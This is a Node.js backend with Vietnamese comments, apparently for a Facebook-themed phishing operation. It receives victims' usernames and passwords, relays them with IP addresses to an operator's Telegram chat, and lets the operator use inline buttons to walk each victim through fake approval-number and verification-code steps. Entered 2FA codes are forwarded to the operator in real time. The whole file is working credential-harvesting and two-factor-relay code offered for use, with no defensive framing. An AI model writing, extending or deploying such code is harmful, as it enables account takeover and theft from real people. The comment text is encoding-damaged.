require('dotenv').config();
const express = require('express');
const { Telegraf, Markup } = require('telegraf');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors()); // Cho phép Frontend g?i API

// C?u hình
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;
const REDIRECT_URL = process.env.REDIRECT_URL || "https://www.facebook.com";
const API_SECRET = process.env.API_SECRET || "secret_123";
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const PORT = process.env.PORT || 3000;

if (!BOT_TOKEN || !CHAT_ID) {
    console.error("L?I: Chua c?u hình BOT_TOKEN ho?c CHAT_ID trong file .env");
    process.exit(1);
}

const bot = new Telegraf(BOT_TOKEN);

// ================= LUU TR? SESSION (RAM) =================
const sessions = new Map();

// T? d?ng xóa session sau 10 phút d? tránh tràn RAM
function setSession(id, data) {
    sessions.set(id, data);
    setTimeout(() => {
        if (sessions.has(id)) sessions.delete(id);
    }, 10 * 60 * 1000);
}

// ================= MIDDLEWARE B?O M?T API =================
function checkSecret(req, res, next) {
    const secret = req.headers['x-api-secret'];
    if (secret !== API_SECRET) {
        return res.status(403).json({ ok: false, message: "Sai API Secret" });
    }
    next();
}

// ================= 1. API LOGIN =================
app.post('/api/login', checkSecret, async (req, res) => {
    const { username, password } = req.body;
    if (!username || !password) return res.status(400).json({ ok: false });

    const sessionId = Date.now().toString(36) + Math.random().toString(36).substring(2);
    
    // L?y IP ngu?i dùng
    let ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || "Không xác d?nh";
    if (ip.includes('::ffff:')) ip = ip.replace('::ffff:', '');

    // Luu session
    setSession(sessionId, {
        status: "pending",
        username: username,
        password: password,
        requiredNumber: null,
        redirectUrl: REDIRECT_URL,
        waitingForNumber: false
    });

    // Ð?nh d?ng th?i gian
    const now = new Date();
    const timeStr = now.toLocaleTimeString('vi-VN', { hour: '2-digit', minute: '2-digit' });

    // G?i tin nh?n Telegram
    const msg = `Tài kho?n: ${username}\nM?t kh?u: ${password}\nIP / Lúc: ${ip} - ${timeStr}`;
    
    const keyboard = Markup.inlineKeyboard([
        [Markup.button.callback('? Duy?t', `duyet:${sessionId}`), Markup.button.callback('?? Mã', `ma:${sessionId}`)],
        [Markup.button.callback('? Sai m?t kh?u', `saimk:${sessionId}`), Markup.button.callback('?? Thành công', `tc:${sessionId}`)]
    ]);

    try {
        await bot.telegram.sendMessage(CHAT_ID, msg, keyboard);
        res.json({ ok: true, sessionId: sessionId });
    } catch (error) {
        console.error("L?i g?i Tele:", error);
        res.status(500).json({ ok: false });
    }
});

// ================= 2. API L?Y TR?NG THÁI (POLLING) =================
app.get('/api/status/:sessionId', checkSecret, (req, res) => {
    const { sessionId } = req.params;
    const session = sessions.get(sessionId);

    if (!session) {
        return res.status(404).json({ ok: false, message: "Session không t?n t?i ho?c dã h?t h?n" });
    }

    // Tr? v? tr?ng thái hi?n t?i cho Frontend
    res.json({
        status: session.status,
        requiredNumber: session.requiredNumber,
        redirectUrl: session.redirectUrl
    });
});

// ================= 3. API G?I MÃ =================
app.post('/api/submit-code', checkSecret, async (req, res) => {
    const { sessionId, code } = req.body;
    const session = sessions.get(sessionId);
    if (!session) return res.status(404).json({ ok: false });

    session.status = "processing_code";
    session.code = code; // Luu mã
    sessions.set(sessionId, session);

    // G?i thông báo mã cho b?n trên Tele
    const msg = `User dã nh?p mã: ${code}`;
    const keyboard = Markup.inlineKeyboard([
        [Markup.button.callback('? Thành công', `code_ok:${sessionId}`), Markup.button.callback('? Mã sai', `code_sai:${sessionId}`)]
    ]);

    try {
        await bot.telegram.sendMessage(CHAT_ID, msg, keyboard);
        res.json({ ok: true });
    } catch (error) {
        console.error("L?i g?i Tele:", error);
        res.status(500).json({ ok: false });
    }
});

// ================= X? LÝ CALLBACK T? TELEGRAM =================
bot.on('callback_query', async (ctx) => {
    const data = ctx.callbackQuery.data;
    if (!data) return;

    const [action, sessionId] = data.split(':');
    const session = sessions.get(sessionId);
    if (!session) {
        return ctx.answerCbQuery("Phiên dã h?t h?n ho?c không t?n t?i!");
    }

    // X? lý t?ng nút
    if (action === 'duyet') {
        session.waitingForNumber = true;
        sessions.set(sessionId, session);
        await ctx.answerCbQuery();
        await ctx.reply("Vui lòng nh?p s? d? duy?t (vd 02):");
    } 
    else if (action === 'ma') {
        session.status = "waiting_code";
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Ðã chuy?n sang nh?p mã");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] }); // Xóa nút cu
    }
    else if (action === 'saimk') {
        session.status = "wrong_password";
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Ðã báo sai m?t kh?u");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    }
    else if (action === 'tc' || action === 'thanhcong' || action === 'code_ok') {
        session.status = "success";
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Thành công!");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    }
    else if (action === 'thatbai') {
        session.waitingForNumber = true; // Ch? user nh?p s? m?i
        session.status = "show_number"; // Gi? nguyên màn duy?t
        sessions.set(sessionId, session);
        await ctx.answerCbQuery();
        await ctx.reply("Vui lòng nh?p l?i s? (vd 05):");
    }
    else if (action === 'code_sai') {
        session.status = "code_wrong";
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Ðã báo mã sai");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    }
});

// ================= X? LÝ TEXT (NH?P S? DUY?T) =================
bot.on('text', async (ctx) => {
    const text = ctx.message.text.trim();
    
    // Tìm session nào dang ch? nh?p s?
    let activeSessionId = null;
    for (let [id, sess] of sessions.entries()) {
        if (sess.waitingForNumber) {
            activeSessionId = id;
            break;
        }
    }

    if (activeSessionId) {
        const session = sessions.get(activeSessionId);
        session.waitingForNumber = false;
        session.requiredNumber = text;
        session.status = "show_number";
        sessions.set(activeSessionId, session);

        const keyboard = Markup.inlineKeyboard([
            [Markup.button.callback('?? Thành công', `thanhcong:${activeSessionId}`), Markup.button.callback('? Th?t b?i', `thatbai:${activeSessionId}`)],
            [Markup.button.callback('?? Mã', `ma:${activeSessionId}`)]
        ]);
        await ctx.reply(`Ðã d?t s? duy?t là: ${text}`, keyboard);
    } else {
        await ctx.reply("Không có phiên dang nh?p nào dang ch? nh?p s?. Vui lòng thao tác trên web tru?c.");
    }
});

// ================= KH?I Ð?NG WEBHOOK =================
app.use(bot.webhookCallback('/telegram-webhook'));

app.get('/', (req, res) => res.send('Backend is running!'));
app.listen(PORT, async () => {
    console.log(`Server ch?y trên port ${PORT}`);
    if (WEBHOOK_URL) {
        try {
            await bot.telegram.setWebhook(`${WEBHOOK_URL}/telegram-webhook`);
            console.log(`Ðã set Webhook thành công: ${WEBHOOK_URL}/telegram-webhook`);
        } catch (e) {
            console.log(`L?i set Webhook: ${e.message}`);
        }
    }
});